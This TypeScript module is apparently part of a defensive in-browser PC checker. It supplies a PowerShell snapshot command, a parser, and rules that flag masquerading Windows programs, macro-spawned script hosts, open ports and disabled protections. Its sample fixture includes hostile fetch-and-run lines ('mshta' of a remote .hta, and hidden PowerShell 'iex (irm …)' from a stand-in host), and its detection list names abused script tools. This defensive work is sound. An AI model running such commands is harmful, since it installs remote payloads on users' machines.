/*
 * The browser PC check: one line for PowerShell that copies a snapshot of the
 * PC to the clipboard, and the code that reads that snapshot in this tab.
 *
 * A web page can't look inside a computer by itself, so the visitor runs the
 * line and pastes the result. Everything here is pure and runs in the browser:
 * the snapshot is never sent anywhere (command lines can contain passwords).
 */
import {
  isLoopback, matchListener, matchProcess, matchStartup, SEVERITY_ORDER,
  type ListenerRecord, type ProcessRecord, type Severity, type StartupRecord,
} from "./detections";

/**
 * Works in Windows PowerShell 5.1 and PowerShell 7 without administrator
 * rights, in about three seconds. netstat and the firewall COM object are used
 * because the matching cmdlets take over ten seconds to load.
 */
export const COLLECTOR_COMMAND = [
  "$f=New-Object -ComObject HNetCfg.FwPolicy2;",
  "[ordered]@{endpointradar=1;",
  "at=(Get-Date).ToUniversalTime().ToString('s')+'Z';",
  "programs=@(Get-CimInstance Win32_Process|Select-Object ProcessId,ParentProcessId,Name,ExecutablePath,CommandLine);",
  "ports=@(@(netstat -ano) -match ':0\\s');",
  "startup=@(Get-CimInstance Win32_StartupCommand|Select-Object Name,Command,Location);",
  "antivirus=@(Get-CimInstance -Namespace root/SecurityCenter2 AntivirusProduct|Select-Object displayName,productState);",
  "firewall=@(1,2,4|ForEach-Object{$f.FirewallEnabled($_)})}",
  "|ConvertTo-Json -Depth 3 -Compress|Set-Clipboard;",
  "'Done. Go back to your browser and press Paste.'",
].join("");

/** The line above, piece by piece, for anyone who wants to know before running it. */
export const COLLECTOR_PARTS: { code: string; meaning: string }[] = [
  { code: "Win32_Process", meaning: "Lists the programs running right now and how each one was started." },
  { code: "netstat -ano", meaning: "Lists the ports where this PC is waiting for connections." },
  { code: "Win32_StartupCommand", meaning: "Lists what starts with Windows." },
  { code: "AntivirusProduct", meaning: "Asks Windows which antivirus is on and up to date." },
  { code: "HNetCfg.FwPolicy2", meaning: "Asks whether Windows Firewall is on." },
  { code: "Set-Clipboard", meaning: "Copies the answers to your clipboard. Nothing is saved, changed or sent." },
];

export interface PcSnapshot {
  takenAt: string | null;
  processes: ProcessRecord[];
  listeners: ListenerRecord[];
  startup: StartupRecord[];
  antivirus: { name: string; on: boolean; current: boolean }[];
  /** Domain, private and public networks; null when Windows didn't say. */
  firewall: [boolean, boolean, boolean] | null;
}

export interface PcFinding {
  id: string;
  title: string;
  severity: Severity;
  why: string;
  fix: string;
  mitre: string;
  /** What was seen on this PC, as label and value pairs. */
  evidence: { label: string; value: string }[];
  /** Why this may be nothing to worry about, when there is a reason to think so. */
  note?: string;
  count: number;
}

export interface PcCheck { name: string; status: "pass" | "fail" | "unknown"; detail: string }

export interface PcResult {
  takenAt: string | null;
  verdict: "act" | "review" | "clear";
  findings: PcFinding[];
  /** Normal things worth knowing about. Never counted as problems. */
  notes: PcFinding[];
  checks: PcCheck[];
  counts: { programs: number; hidden: number; listeners: number; startup: number };
}

const MAX_TEXT = 12 * 1024 * 1024;
const MAX_ROWS = 5_000;

const isObject = (value: unknown): value is Record<string, unknown> => typeof value === "object" && value !== null && !Array.isArray(value);
const text = (value: unknown, max = 8_000) => (typeof value === "string" ? value.slice(0, max) : "");
const whole = (value: unknown) => (typeof value === "number" && Number.isInteger(value) && value >= 0 ? value : 0);

/** PowerShell writes a list as an array, a lone object, or {value: [...], Count}. */
function rows(value: unknown): unknown[] {
  const list = Array.isArray(value) ? value : isObject(value) && Array.isArray(value.value) ? value.value : value == null ? [] : [value];
  return list.slice(0, MAX_ROWS);
}

function parseListener(line: unknown, names: Map<number, string>): ListenerRecord[] {
  // "TCP  0.0.0.0:445  0.0.0.0:0  LISTENING  4". The state is translated on
  // some Windows versions, so a remote port of 0 is what marks a listener.
  const match = /^\s*(TCP)\s+(\S+):(\d{1,5})\s+\S+:0\s+(?:.*\s)?(\d+)\s*$/i.exec(text(line, 400));
  if (!match) return [];
  const pid = Number(match[4]);
  return [{ protocol: "TCP", address: match[2].replace(/^\[|\]$/g, ""), port: Number(match[3]), pid, processName: names.get(pid) ?? "" }];
}

/** Reads pasted text into a snapshot, or throws an Error whose message says what to do. */
export function parseSnapshot(pasted: string): PcSnapshot {
  if (pasted.length > MAX_TEXT) throw new Error("That's larger than this page can read. Run the line again and paste only its result.");
  const start = pasted.indexOf("{");
  const looksLikeResult = /"endpointradar"\s*:\s*1/.test(pasted);
  if (!looksLikeResult) {
    if (/HNetCfg\.FwPolicy2|Win32_StartupCommand/.test(pasted)) {
      throw new Error("That's the line itself. Paste it into PowerShell first and press Enter. When it says Done, come back and paste here.");
    }
    if (!pasted.trim()) throw new Error("Your clipboard is empty. Run the line in PowerShell, wait for Done, then paste here.");
    throw new Error("That isn't a PC check result. Run the line in PowerShell, wait for Done, then paste here.");
  }
  let raw: unknown;
  try {
    raw = JSON.parse(pasted.slice(start, pasted.lastIndexOf("}") + 1));
  } catch {
    throw new Error("Part of the result is missing. Run the line again, wait for Done, then paste all of it.");
  }
  if (!isObject(raw)) throw new Error("That isn't a PC check result. Run the line again and paste what it copies.");

  const processes = rows(raw.programs).flatMap((item): ProcessRecord[] => {
    if (!isObject(item) || !text(item.Name)) return [];
    return [{ pid: whole(item.ProcessId), ppid: whole(item.ParentProcessId), name: text(item.Name, 260), path: text(item.ExecutablePath, 1_000), command: text(item.CommandLine) }];
  });
  if (!processes.length) throw new Error("The result has no running programs in it, so there is nothing to check. Run the line again and paste all of it.");
  const names = new Map(processes.map((process) => [process.pid, process.name]));
  const firewall = rows(raw.firewall);
  const takenAt = text(raw.at, 40);

  return {
    takenAt: Number.isNaN(Date.parse(takenAt)) ? null : takenAt,
    processes,
    listeners: rows(raw.ports).flatMap((line) => parseListener(line, names)),
    startup: rows(raw.startup).flatMap((item): StartupRecord[] =>
      isObject(item) ? [{ name: text(item.Name, 260) || "Unnamed", command: text(item.Command, 2_000), location: text(item.Location, 500) }] : []),
    antivirus: rows(raw.antivirus).flatMap((item) => {
      if (!isObject(item) || typeof item.productState !== "number") return [];
      // Windows Security packs the state into one number: these four bits say
      // whether the product is on, and these say whether it is out of date.
      return [{ name: text(item.displayName, 120) || "Antivirus", on: ((item.productState >> 12) & 0xf) === 1, current: ((item.productState >> 4) & 0xf) === 0 }];
    }),
    firewall: firewall.length === 3 && firewall.every((on) => typeof on === "boolean") ? (firewall as [boolean, boolean, boolean]) : null,
  };
}

/* ── Context: what makes a match more or less worrying ─────────── */

/** Where Windows keeps the programs whose names malware likes to borrow. */
const SYSTEM_HOME: Record<string, RegExp> = {
  ...Object.fromEntries(["svchost.exe", "lsass.exe", "csrss.exe", "services.exe", "smss.exe", "wininit.exe", "winlogon.exe", "spoolsv.exe", "taskhostw.exe"]
    .map((name) => [name, /^[a-z]:\\windows\\(?:system32|syswow64)\\[^\\]+$/i])),
  "explorer.exe": /^[a-z]:\\windows\\(?:syswow64\\)?explorer\.exe$/i,
};
const OFFICE = /^(?:winword|excel|powerpnt|outlook|onenote|msaccess|mspub)\.exe$/i;
const SCRIPT_HOST = /^(?:powershell|pwsh|cmd|mshta|wscript|cscript|rundll32|regsvr32|certutil|bitsadmin)\.exe$/i;
/** Programs that start PowerShell this way as part of normal work, by install folder as well as name. */
const DEVELOPER_TOOL = /\\(?:program files(?: \(x86\))?|appdata\\local\\programs|windowsapps|appdata\\local\\(?:anthropicclaude|claude|github[^\\]*|jetbrains))\\.*(?:code|cursor|windsurf|claude|codex|devenv|idea64|pycharm64|webstorm64|rider64|node|git|gh|githubdesktop|docker desktop)[^\\]*\.exe$/i;

function ancestors(process: ProcessRecord, byPid: Map<number, ProcessRecord>): ProcessRecord[] {
  const chain: ProcessRecord[] = [];
  const seen = new Set([process.pid]);
  let next = byPid.get(process.ppid);
  while (next && !seen.has(next.pid) && chain.length < 8) {
    chain.push(next);
    seen.add(next.pid);
    next = byPid.get(next.ppid);
  }
  return chain;
}

const shorten = (value: string, max = 400) => (value.length > max ? `${value.slice(0, max)}…` : value);

export function analyseSnapshot(snapshot: PcSnapshot): PcResult {
  const { processes, listeners, startup, antivirus, firewall } = snapshot;
  const byPid = new Map(processes.map((process) => [process.pid, process]));
  const grouped = new Map<string, PcFinding>();
  const notes: PcFinding[] = [];
  const add = (key: string, finding: Omit<PcFinding, "count">) => {
    const existing = grouped.get(key);
    if (existing) existing.count += 1;
    else grouped.set(key, { ...finding, count: 1 });
  };

  /* Running programs */
  for (const process of processes) {
    const chain = ancestors(process, byPid);
    const evidence = [
      { label: "Program", value: process.path || process.name },
      ...(process.command ? [{ label: "Command", value: shorten(process.command) }] : []),
      { label: "Started by", value: chain.length ? chain.slice(0, 4).map((parent) => parent.name).join(" ← ") : "A program that has already closed" },
    ];
    const home = SYSTEM_HOME[process.name.toLowerCase()];
    if (home && process.path && !home.test(process.path)) {
      add(`fake:${process.path.toLowerCase()}`, {
        id: "ER-PROC-020", severity: "CRITICAL", mitre: "T1036.005", evidence,
        title: `A program is using the name of a Windows part: ${process.name}`,
        why: `The real ${process.name} lives in the Windows folder. This one is somewhere else, which is how malware hides in a list of programs.`,
        fix: "Disconnect from the internet and run a full antivirus scan. Don't delete the file by hand first.",
      });
    }
    if (chain[0] && OFFICE.test(chain[0].name) && SCRIPT_HOST.test(process.name)) {
      add(`office:${chain[0].name}:${process.name}`, {
        id: "ER-PROC-021", severity: "HIGH", mitre: "T1204.002", evidence,
        title: "An Office document started a script tool",
        why: `${chain[0].name} started ${process.name}. Documents rarely need to do that, and harmful macros nearly always do.`,
        fix: "Close the document. If it came by email or download, run a full antivirus scan and tell your IT team if you have one.",
      });
    }
    const tool = chain.find((parent) => DEVELOPER_TOOL.test(parent.path));
    for (const rule of matchProcess(process)) {
      add(`${rule.id}:${(process.path || process.name).toLowerCase()}:${tool?.name ?? ""}`, {
        id: rule.id, title: rule.title, mitre: rule.mitre, why: rule.why, fix: rule.fix, evidence,
        severity: tool ? "LOW" : rule.severity,
        ...(tool ? { note: `Probably normal: it was started by ${tool.name}, a developer tool that often works this way. Check it only if you don't use ${tool.name}.` } : {}),
      });
    }
  }

  /* Startup items */
  const flaggedStartup = startup.filter((entry) => {
    const rule = matchStartup(entry);
    if (!rule) return false;
    add(`${rule.id}:${entry.name}:${entry.command}`, {
      ...rule, title: `${rule.title}: ${entry.name}`,
      evidence: [{ label: "Runs", value: shorten(entry.command) }, { label: "Set in", value: entry.location || "Not reported" }],
    });
    return true;
  });

  /* Ports other devices might reach */
  const open = listeners.filter((listener) => !isLoopback(listener.address));
  const firewallOn = firewall?.every(Boolean) ?? false;
  const seenPorts = new Set<number>();
  let riskyPorts = 0;
  for (const listener of open) {
    const rule = matchListener(listener);
    if (!rule || seenPorts.has(listener.port)) continue;
    seenPorts.add(listener.port);
    const evidence = [
      { label: "Port", value: `${listener.port} (${rule.service})` },
      { label: "Program", value: listener.processName || "Not reported" },
    ];
    // Every Windows PC listens on 445; its firewall is what keeps others out.
    if (listener.port === 445 && listener.pid === 4 && firewall?.[2] !== false) {
      notes.push({
        id: rule.id, mitre: rule.mitre, severity: "INFO", count: 1, evidence,
        title: "Windows file sharing is ready to use",
        why: `This is normal: Windows opens port 445 on every PC. ${firewallOn ? "Your firewall is on, which blocks it on public networks." : "Windows Firewall is what blocks it on public networks."}`,
        fix: "Nothing to do. When you join a café or airport network, choose Public.",
      });
      continue;
    }
    riskyPorts += 1;
    add(`port:${listener.port}`, {
      id: rule.id, severity: rule.severity, mitre: rule.mitre, evidence,
      title: `${rule.service} is open to your network`,
      why: `${rule.why}${firewallOn ? " Windows Firewall is on and may still be blocking it; this check can't tell." : ""}`,
      fix: rule.fix,
    });
  }

  /* Antivirus and firewall */
  const working = antivirus.filter((product) => product.on);
  if (antivirus.length && !working.length) {
    add("av", {
      id: "ER-HOST-001", severity: "CRITICAL", mitre: "T1562.001",
      title: "No antivirus is running",
      why: "Windows lists an antivirus, but says it is switched off. Harmful files won't be stopped.",
      fix: "Open Windows Security, Virus & threat protection, Manage settings, and turn on Real-time protection. If you use another antivirus, open it and check it.",
      evidence: [{ label: "Installed", value: antivirus.map((product) => product.name).join(", ") }],
    });
  } else if (working.length && !working.some((product) => product.current)) {
    add("av-old", {
      id: "ER-HOST-002", severity: "MEDIUM", mitre: "T1562.001",
      title: "Your antivirus is out of date",
      why: "It needs regular updates to recognise new threats.",
      fix: "Open Windows Security, Virus & threat protection, Protection updates, and press Check for updates.",
      evidence: [{ label: "Antivirus", value: working.map((product) => product.name).join(", ") }],
    });
  }
  if (firewall && !firewallOn) {
    const off = ["work (domain)", "home (private)", "public"].filter((_, index) => !firewall[index]);
    add("firewall", {
      id: "ER-HOST-003", severity: "HIGH", mitre: "T1562.004",
      title: `Windows Firewall is off for ${off.join(" and ")} networks`,
      why: "The firewall stops other devices from reaching programs on this PC. Another security product may be doing this job instead.",
      fix: "Open Windows Security, Firewall & network protection, and turn it on for each network.",
      evidence: [{ label: "Off for", value: off.join(", ") }],
    });
  }

  const findings = [...grouped.values()].sort((a, b) => SEVERITY_ORDER[a.severity] - SEVERITY_ORDER[b.severity] || a.id.localeCompare(b.id));
  const hidden = processes.filter((process) => !process.command && !process.path).length;
  const programFindings = findings.filter((finding) => finding.id.startsWith("ER-PROC") && finding.severity !== "LOW").length;
  const visible = processes.length - hidden;

  const checks: PcCheck[] = [
    antivirus.length
      ? { name: "Antivirus", status: working.length ? "pass" : "fail", detail: working.length ? `${working[0].name} is on${working.some((product) => product.current) ? " and up to date" : " but out of date"}.` : "Installed but switched off." }
      : { name: "Antivirus", status: "unknown", detail: "Windows didn't report one. Open Windows Security to check." },
    firewall
      ? { name: "Windows Firewall", status: firewallOn ? "pass" : "fail", detail: firewallOn ? "On for all network types." : "Off for at least one network type." }
      : { name: "Windows Firewall", status: "unknown", detail: "Windows didn't report it." },
    {
      name: "Running programs",
      status: programFindings ? "fail" : visible ? "pass" : "unknown",
      detail: `${visible} of ${processes.length} checked in full.${hidden ? ` Windows hides the details of the other ${hidden} without administrator rights.` : ""}`,
    },
    listeners.length
      ? { name: "Open ports", status: riskyPorts ? "fail" : "pass", detail: riskyPorts ? `${riskyPorts} worth a look, out of ${open.length} other devices could try.` : `${open.length} found, none on our list of risky services.` }
      : { name: "Open ports", status: "unknown", detail: "No list was returned, so this wasn't checked." },
    startup.length
      ? { name: "Startup items", status: flaggedStartup.length ? "fail" : "pass", detail: `${startup.length} checked. Scheduled tasks and services aren't included.` }
      : { name: "Startup items", status: "unknown", detail: "Windows returned none." },
  ];

  return {
    takenAt: snapshot.takenAt,
    verdict: findings.some((finding) => SEVERITY_ORDER[finding.severity] <= 1) ? "act" : findings.length ? "review" : "clear",
    findings, notes, checks,
    counts: { programs: processes.length, hidden, listeners: open.length, startup: startup.length },
  };
}

/* ── A made-up PC, for the example ─────────────────────────────── */

const SYS = "C:\\Windows\\System32\\";
/** A fictional PC whose owner pasted a "prove you're human" command. */
export const SAMPLE_SNAPSHOT: PcSnapshot = {
  takenAt: null,
  processes: [
    { pid: 4, ppid: 0, name: "System", path: "", command: "" },
    { pid: 620, ppid: 4, name: "lsass.exe", path: "", command: "" },
    { pid: 900, ppid: 620, name: "svchost.exe", path: `${SYS}svchost.exe`, command: `${SYS}svchost.exe -k netsvcs` },
    { pid: 2100, ppid: 1, name: "explorer.exe", path: "C:\\Windows\\explorer.exe", command: "C:\\Windows\\Explorer.EXE" },
    { pid: 3300, ppid: 2100, name: "chrome.exe", path: "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe", command: "\"C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe\"" },
    { pid: 4410, ppid: 2100, name: "mshta.exe", path: `${SYS}mshta.exe`, command: "mshta https://verify-human.example/check.hta" },
    { pid: 4460, ppid: 4410, name: "powershell.exe", path: `${SYS}WindowsPowerShell\\v1.0\\powershell.exe`, command: "powershell -w hidden -c \"iex (irm https://cdn.example/a.txt)\"" },
    { pid: 5120, ppid: 4460, name: "svchost.exe", path: "C:\\Users\\Sample\\AppData\\Roaming\\svchost.exe", command: "C:\\Users\\Sample\\AppData\\Roaming\\svchost.exe" },
  ],
  listeners: [
    { protocol: "TCP", address: "0.0.0.0", port: 445, pid: 4, processName: "System" },
    { protocol: "TCP", address: "0.0.0.0", port: 3389, pid: 900, processName: "svchost.exe" },
  ],
  startup: [
    { name: "OneDrive", command: "\"C:\\Program Files\\Microsoft OneDrive\\OneDrive.exe\" /background", location: "HKU\\Sample\\Run" },
    { name: "Updater", command: "wscript.exe C:\\Users\\Sample\\AppData\\Roaming\\u.vbs", location: "HKU\\Sample\\Run" },
  ],
  antivirus: [{ name: "Windows Defender", on: true, current: true }],
  firewall: [true, true, true],
};
